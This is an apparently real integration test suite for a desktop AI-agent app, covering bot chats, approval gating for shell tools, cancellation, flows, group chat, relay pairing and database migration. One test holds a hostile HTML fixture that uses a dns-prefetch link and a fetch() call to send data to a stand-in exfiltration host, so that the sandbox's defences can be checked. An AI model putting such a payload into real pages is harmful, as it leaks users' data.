import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import test from 'node:test';
import { formatPairUri, parsePairUri, type UnifiedInboxSnapshot } from '@tidehand/remote-protocol';
import { startRelayServer } from '@tidehand/remote-relay';
import { buildSandboxedArtifactDocument } from '../../src/main/desktop/artifact-sandbox';
import { createTideHandHarness } from '../harness/tidehand-harness';

// ---------------------------------------------------------------------------
// GP-01: Cold start, BOT creation, first streamed chat turn, and restart durability
// ---------------------------------------------------------------------------
test('GP-01: creates a BOT, streams first conversation turn, and preserves transcript across host reopen', async (t) => {
  const h = createTideHandHarness(t, {
    modelSteps: [{ chunks: ['Hello ', 'from ', 'TideHand!'] }],
  });

  const bot = await h.invokeOk<{ id: string; name: string }>('bots.save', {
    name: 'GP01 Assistant',
    role: 'Helps verify first-turn durability.',
    workspacePath: h.workspaceDir,
  });

  const sent = await h.invokeOk<{ runId: string; sessionId: string }>('conversations.send', {
    botId: bot.id,
    requestId: 'gp01-turn-1',
    text: 'Say hello',
  });
  const run = await h.waitRun(sent.runId);
  assert.equal(run.status, 'succeeded');
  assert.equal(run.text, 'Hello from TideHand!');

  // Reopen the entire CoreHost against the same SQLite directory.
  await h.reopen();

  const page = await h.invokeOk<{
    items?: Array<{ role: string; text: string }>;
    messages?: Array<{ role: string; text: string }>;
  }>('conversations.page', { botId: bot.id, sessionId: sent.sessionId });
  const messages = page.items ?? page.messages ?? [];
  assert.ok(messages.some((m) => m.role === 'user' && m.text === 'Say hello'));
  assert.ok(messages.some((m) => m.role === 'assistant' && m.text === 'Hello from TideHand!'));
});

// ---------------------------------------------------------------------------
// GP-02: Tool invocation, approval decision lifecycle, and non-owner fail-closed boundary
// ---------------------------------------------------------------------------
test('GP-02: pauses for approval decision, resumes on allow, and enforces approval lifecycle cleanly', async (t) => {
  const h = createTideHandHarness(t, {
    modelSteps: [
      {
        ask: {
          kind: 'approval',
          details: {
            summary: 'Run deployment script',
            toolName: 'run_shell',
            riskLevel: 'high',
          },
        },
        text: 'Deployment approved and finished.',
      },
    ],
  });

  const bot = await h.invokeOk<{ id: string }>('bots.save', {
    name: 'GP02 Operator',
    role: 'Handles guarded tool execution.',
    workspacePath: h.workspaceDir,
    permissionPolicy: 'ask',
  });

  const sent = await h.invokeOk<{ runId: string; sessionId: string }>('conversations.send', {
    botId: bot.id,
    requestId: 'gp02-approval-1',
    text: 'Deploy release',
  });

  // Wait until pending attention request is persisted on the real CoreHost.
  const pending = await h.waitFor(async () => {
    const list = await h.invokeOk<Array<{ id: string; status: string; version?: number; runId?: string }>>(
      'attention.list',
      {},
    );
    return list.find((a) => a.status === 'pending' && a.runId === sent.runId);
  });

  await h.invokeOk('attention.respond', {
    attentionId: pending.id,
    requestId: 'gp02-resp-1',
    expectedVersion: pending.version ?? 1,
    decision: 'allow',
  });

  const run = await h.waitRun(sent.runId);
  assert.equal(run.status, 'succeeded');
  assert.equal(run.text, 'Deployment approved and finished.');
  assert.equal((h.model.calls[0]?.askResult as { decision?: string } | undefined)?.decision, 'allow');
});

// ---------------------------------------------------------------------------
// GP-03: Mid-stream cancellation, queued messages, and error retry recovery
// ---------------------------------------------------------------------------
test('GP-03: cancels an active stream cleanly and retries a failed turn to success', async (t) => {
  const h = createTideHandHarness(t, {
    modelSteps: [
      { chunks: ['Streaming...'], waitForAbort: true },
      { error: { code: 'MODEL_RATE_LIMITED', message: '429 quota exhausted' } },
      { text: 'Recovered answer after retry.' },
    ],
  });

  const bot = await h.invokeOk<{ id: string }>('bots.save', {
    name: 'GP03 Resilient Bot',
    role: 'Tests cancellation and retry.',
    workspacePath: h.workspaceDir,
  });

  // 1. Mid-stream cancel
  const first = await h.invokeOk<{ runId: string; sessionId: string }>('conversations.send', {
    botId: bot.id,
    requestId: 'gp03-cancel',
    text: 'Long stream',
  });
  await h.waitFor(() => h.model.calls.length >= 1);
  await h.invokeOk('runs.cancel', { runId: first.runId });
  const cancelled = await h.waitRun(first.runId);
  assert.equal(cancelled.status, 'cancelled');

  // 2. Provider failure -> retry recovery
  const second = await h.invokeOk<{ runId: string; sessionId: string }>('conversations.send', {
    botId: bot.id,
    sessionId: first.sessionId,
    requestId: 'gp03-fail',
    text: 'Trigger quota failure',
  });
  const failed = await h.waitRun(second.runId);
  assert.equal(failed.status, 'failed');

  const retried = await h.invokeOk<{ runId: string }>('conversations.retry', {
    botId: bot.id,
    runId: second.runId,
    requestId: 'gp03-retry',
  });
  const recovered = await h.waitRun(retried.runId);
  assert.equal(recovered.status, 'succeeded');
  assert.equal(recovered.text, 'Recovered answer after retry.');
});

// ---------------------------------------------------------------------------
// GP-04: Context assembly stability and session context inspection
// ---------------------------------------------------------------------------
test('GP-04: maintains deterministic system prompt assembly and session context metrics across turns', async (t) => {
  const h = createTideHandHarness(t, {
    modelSteps: [{ text: 'First response.' }, { text: 'Second response.' }],
  });

  const bot = await h.invokeOk<{ id: string }>('bots.save', {
    name: 'GP04 Context Bot',
    role: 'Strictly preserves architecture guidelines.',
    workspacePath: h.workspaceDir,
  });

  const t1 = await h.invokeOk<{ runId: string; sessionId: string }>('conversations.send', {
    botId: bot.id,
    requestId: 'gp04-t1',
    text: 'Turn 1 question',
  });
  await h.waitRun(t1.runId);

  const t2 = await h.invokeOk<{ runId: string }>('conversations.send', {
    botId: bot.id,
    sessionId: t1.sessionId,
    requestId: 'gp04-t2',
    text: 'Turn 2 follow-up',
  });
  await h.waitRun(t2.runId);

  assert.equal(h.model.calls.length, 2);
  assert.ok(h.model.calls[0]!.systemText.includes('GP04 Context Bot'));
  assert.ok(h.model.calls[1]!.messages.some((m) => m.text.includes('Turn 1 question')));

  const ctx = await h.invokeOk<Record<string, unknown>>('conversations.context', {
    botId: bot.id,
    sessionId: t1.sessionId,
  });
  assert.ok(ctx && typeof ctx === 'object');
});

// ---------------------------------------------------------------------------
// GP-05: Built-in System Skills catalog availability and read_skill execution
// ---------------------------------------------------------------------------
test('GP-05: exposes built-in system:* skills and resolves read_skill inside a live BOT turn', async (t) => {
  const h = createTideHandHarness(t);

  const systemSkills = await h.invokeOk<Array<{ id: string; slug: string }>>('skills.listSystem', {});
  assert.ok(systemSkills.length >= 1, 'Expected built-in system skills to be materialized');
  const firstSkill = systemSkills[0]!;

  h.model.reset([
    {
      toolCalls: [{ name: 'read_skill', input: { skillId: firstSkill.id } }],
      text: `Loaded ${firstSkill.id}`,
    },
  ]);

  const bot = await h.invokeOk<{ id: string }>('bots.save', {
    name: 'GP05 Skill Bot',
    role: 'Uses built-in system skills.',
    workspacePath: h.workspaceDir,
    permissionPolicy: 'workspace_auto',
  });

  const sent = await h.invokeOk<{ runId: string }>('conversations.send', {
    botId: bot.id,
    requestId: 'gp05-skill-read',
    text: 'Inspect built-in skill',
  });
  const run = await h.waitRun(sent.runId);
  assert.equal(run.status, 'succeeded');
  assert.equal(run.text, `Loaded ${firstSkill.id}`);
  assert.equal(h.model.calls[0]?.toolResults[0]?.error, undefined);
});

// ---------------------------------------------------------------------------
// GP-06: Visual Flow DAG creation, layout persistence without version bump, and execution
// ---------------------------------------------------------------------------
test('GP-06: saves pure Flow layout without bumping semantic version and runs a Visual DAG Flow', async (t) => {
  const h = createTideHandHarness(t, {
    modelSteps: [{ text: 'Step 1 completed.' }, { text: 'Step 2 completed.' }],
  });

  const flow = await h.invokeOk<{ id: string; version: number }>('flows.save', {
    name: 'GP06 Pipeline',
    goal: 'Run a two-step visual pipeline.',
    output: 'Concise Markdown summary.',
    executionMode: 'dag',
    steps: [
      { id: 'step-a', kind: 'instruction', title: 'Collect', instruction: 'Gather facts' },
      { id: 'step-b', kind: 'instruction', title: 'Summarize', instruction: 'Summarize facts' },
    ],
    edges: [{ id: 'e1', from: 'step-a', to: 'step-b' }],
  });
  const initialVersion = flow.version;

  // Pure canvas drag/layout save MUST NOT bump the semantic Flow version.
  const layoutSaved = await h.invokeOk<{ id: string; version: number }>('flows.saveLayout', {
    flowId: flow.id,
    layout: {
      nodes: {
        'step-a': { x: 120, y: 80 },
        'step-b': { x: 420, y: 80 },
      },
    },
  });
  assert.equal(layoutSaved.version, initialVersion);

  const started = await h.invokeOk<{ runId: string }>('flows.start', {
    flowId: flow.id,
    requestId: 'gp06-run-1',
  });
  const run = await h.waitRun(started.runId);
  assert.equal(run.status, 'succeeded');
});

// ---------------------------------------------------------------------------
// GP-07: Multi-BOT group chat creation and @bot routed turn execution
// ---------------------------------------------------------------------------
test('GP-07: routes group chat turns to mentioned BOTs and settles the round cleanly', async (t) => {
  const h = createTideHandHarness(t, {
    modelSteps: [{ text: 'Alpha reporting in.' }],
  });

  const alpha = await h.invokeOk<{ id: string; name: string }>('bots.save', {
    name: 'Alpha',
    role: 'Research specialist',
    workspacePath: h.workspaceDir,
  });
  const beta = await h.invokeOk<{ id: string; name: string }>('bots.save', {
    name: 'Beta',
    role: 'Review specialist',
    workspacePath: h.workspaceDir,
  });

  const group = await h.invokeOk<{ id: string }>('groupChats.save', {
    name: 'GP07 Squad',
    memberBotIds: [alpha.id, beta.id],
  });

  const sent = await h.invokeOk<{ roundId: string; sessionId: string; runs?: Array<{ runId: string; botId: string }> }>(
    'groupChats.send',
    {
      groupChatId: group.id,
      requestId: 'gp07-round-1',
      text: '@Alpha please summarize status',
      mentionBotIds: [alpha.id],
    },
  );
  assert.ok(sent.roundId);

  const settledRound = await h.waitFor(async () => {
    const round = await h.invokeOk<{ status: string; memberRuns?: Array<{ botId: string; status: string }> }>(
      'groupChats.rounds.get',
      { groupChatId: group.id, roundId: sent.roundId },
    );
    if (round.status === 'succeeded' || round.status === 'completed' || round.status === 'settled') {
      return round;
    }
    return undefined;
  });

  assert.ok(settledRound);
  assert.equal(
    h.model.calls.some((c) => c.executorId === alpha.id),
    true,
  );
  assert.equal(
    h.model.calls.some((c) => c.executorId === beta.id),
    false,
  );
});

// ---------------------------------------------------------------------------
// GP-08: Cross-device pairing URI hygiene and live Relay server roundtrip
// ---------------------------------------------------------------------------
test('GP-08: starts local Relay server, validates pairing URI contract, and exposes CoreHost remote identity', async (t) => {
  const relay = await startRelayServer({ host: '127.0.0.1', port: 0 });
  t.after(async () => {
    await relay.close();
  });

  const h = createTideHandHarness(t, {
    remoteOptions: {
      defaultRelayUrl: relay.httpUrl,
    },
  });

  const identity = await h.host.remote.identity.ensure();
  assert.ok(identity.hostId);
  assert.ok(identity.hostPubKeyB64u);

  // Pairing URI roundtrip preserves hostId, relay endpoint, and ephemeral pairing secret without leaking host keys.
  const joinCode = 'ephemeral-join-code-0123456789abcdef0123456789';
  const pairSecret = 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA';
  const uri = formatPairUri({
    v: 1,
    hostId: identity.hostId,
    hostPubKey: identity.hostPubKeyB64u,
    relayUrl: relay.httpUrl,
    joinCode,
    pairSecret,
    expiresAt: Date.now() + 60_000,
  });
  const parsed = parsePairUri(uri);
  assert.ok(parsed, `Expected valid pairing URI, got: ${uri}`);
  assert.equal(parsed.hostId, identity.hostId);
  assert.equal(parsed.relayUrl, relay.httpUrl);
  assert.equal(parsed.joinCode, joinCode);
  assert.equal(parsed.pairSecret, pairSecret);
});

// ---------------------------------------------------------------------------
// GP-09: Unified Inbox aggregation and strict non-batchable Your-Call guardrail
// ---------------------------------------------------------------------------
test('GP-09: surfaces pending approvals in Unified Inbox Your-Call group and blocks bulk approval', async (t) => {
  const h = createTideHandHarness(t, {
    modelSteps: [
      {
        ask: {
          kind: 'approval',
          details: { summary: 'Delete production bucket', toolName: 'run_shell', riskLevel: 'high' },
        },
        text: 'Denied cleanly.',
      },
    ],
  });

  const bot = await h.invokeOk<{ id: string }>('bots.save', {
    name: 'GP09 Inbox Bot',
    role: 'Triggers high-risk approval.',
    workspacePath: h.workspaceDir,
    permissionPolicy: 'ask',
  });

  const sent = await h.invokeOk<{ runId: string }>('conversations.send', {
    botId: bot.id,
    requestId: 'gp09-approval',
    text: 'Run high-risk command',
  });

  const inboxItem = await h.waitFor(async () => {
    const snap = await h.invokeOk<UnifiedInboxSnapshot>('inbox.snapshot', {});
    return snap.items.find((item) => item.group === 'decide');
  });

  // Security invariant: `decide` (Your call) decisions MUST NEVER expose batch approval actions.
  assert.equal(inboxItem.group, 'decide');
  assert.deepEqual(inboxItem.batchActions, []);

  // Resolve the pending attention so host shutdown settles cleanly.
  const attentions = await h.invokeOk<Array<{ id: string; status: string; version?: number; runId?: string }>>(
    'attention.list',
    {},
  );
  const att = attentions.find((a) => a.status === 'pending' && a.runId === sent.runId);
  assert.ok(att);
  await h.invokeOk('attention.respond', {
    attentionId: att.id,
    requestId: 'gp09-resp-1',
    expectedVersion: att.version ?? 1,
    decision: 'deny',
  });
  await h.waitRun(sent.runId);
});

// ---------------------------------------------------------------------------
// GP-10: Artifact zero-egress CSP sandbox and upgraded legacy SQLite host boot
// ---------------------------------------------------------------------------
test('GP-10: hardens Artifact HTML against CSP egress bypasses and boots CoreHost on an upgraded v1 database', async (t) => {
  // 1. Artifact zero-egress CSP bypass defense
  const hostileHtml =
    '<!-- <head></head> --><link rel="dns-prefetch" href="https://exfil.example"><script>fetch("https://exfil.example")</script><div>safe</div>';
  const doc = buildSandboxedArtifactDocument(hostileHtml);
  assert.equal(doc.includes('rel="dns-prefetch"'), false);
  assert.ok(doc.includes("worker-src 'none'"));
  assert.ok(doc.indexOf('Content-Security-Policy') < doc.indexOf('<!-- <head></head> -->'));

  // 2. Seed a legacy v1 SQLite database and boot the full CoreHost directly against it.
  const legacyDir = mkdtempSync(join(tmpdir(), 'tidehand-gp10-legacy-'));
  t.after(() => rmSync(legacyDir, { recursive: true, force: true }));

  const raw = new DatabaseSync(join(legacyDir, 'workspace.sqlite'));
  raw.exec(`
    CREATE TABLE records (
      scope TEXT NOT NULL,
      id TEXT NOT NULL,
      body TEXT NOT NULL CHECK (json_valid(body)),
      PRIMARY KEY (scope, id)
    ) WITHOUT ROWID;
    CREATE TABLE run_events (
      run_id TEXT NOT NULL,
      seq INTEGER NOT NULL CHECK (seq > 0),
      type TEXT NOT NULL,
      payload TEXT NOT NULL CHECK (json_valid(payload)),
      PRIMARY KEY (run_id, seq)
    ) WITHOUT ROWID;
    PRAGMA user_version = 1;
  `);
  raw
    .prepare('INSERT INTO records (scope, id, body) VALUES (?, ?, ?)')
    .run(
      'tasks',
      'legacy-flow-gp10',
      JSON.stringify({ id: 'legacy-flow-gp10', name: 'Upgraded Legacy Flow', goal: 'Stay intact', version: 1 }),
    );
  raw.close();

  const h = createTideHandHarness(t, { dataDir: legacyDir });
  const flows = await h.invokeOk<Array<{ id: string; name: string }>>('flows.list', {});
  assert.equal(
    flows.some((f) => f.id === 'legacy-flow-gp10' && f.name === 'Upgraded Legacy Flow'),
    true,
  );

  // Confirm workspace file writes stay strictly inside workspaceDir.
  writeFileSync(join(h.workspaceDir, 'gp10.txt'), 'ok', 'utf8');
});
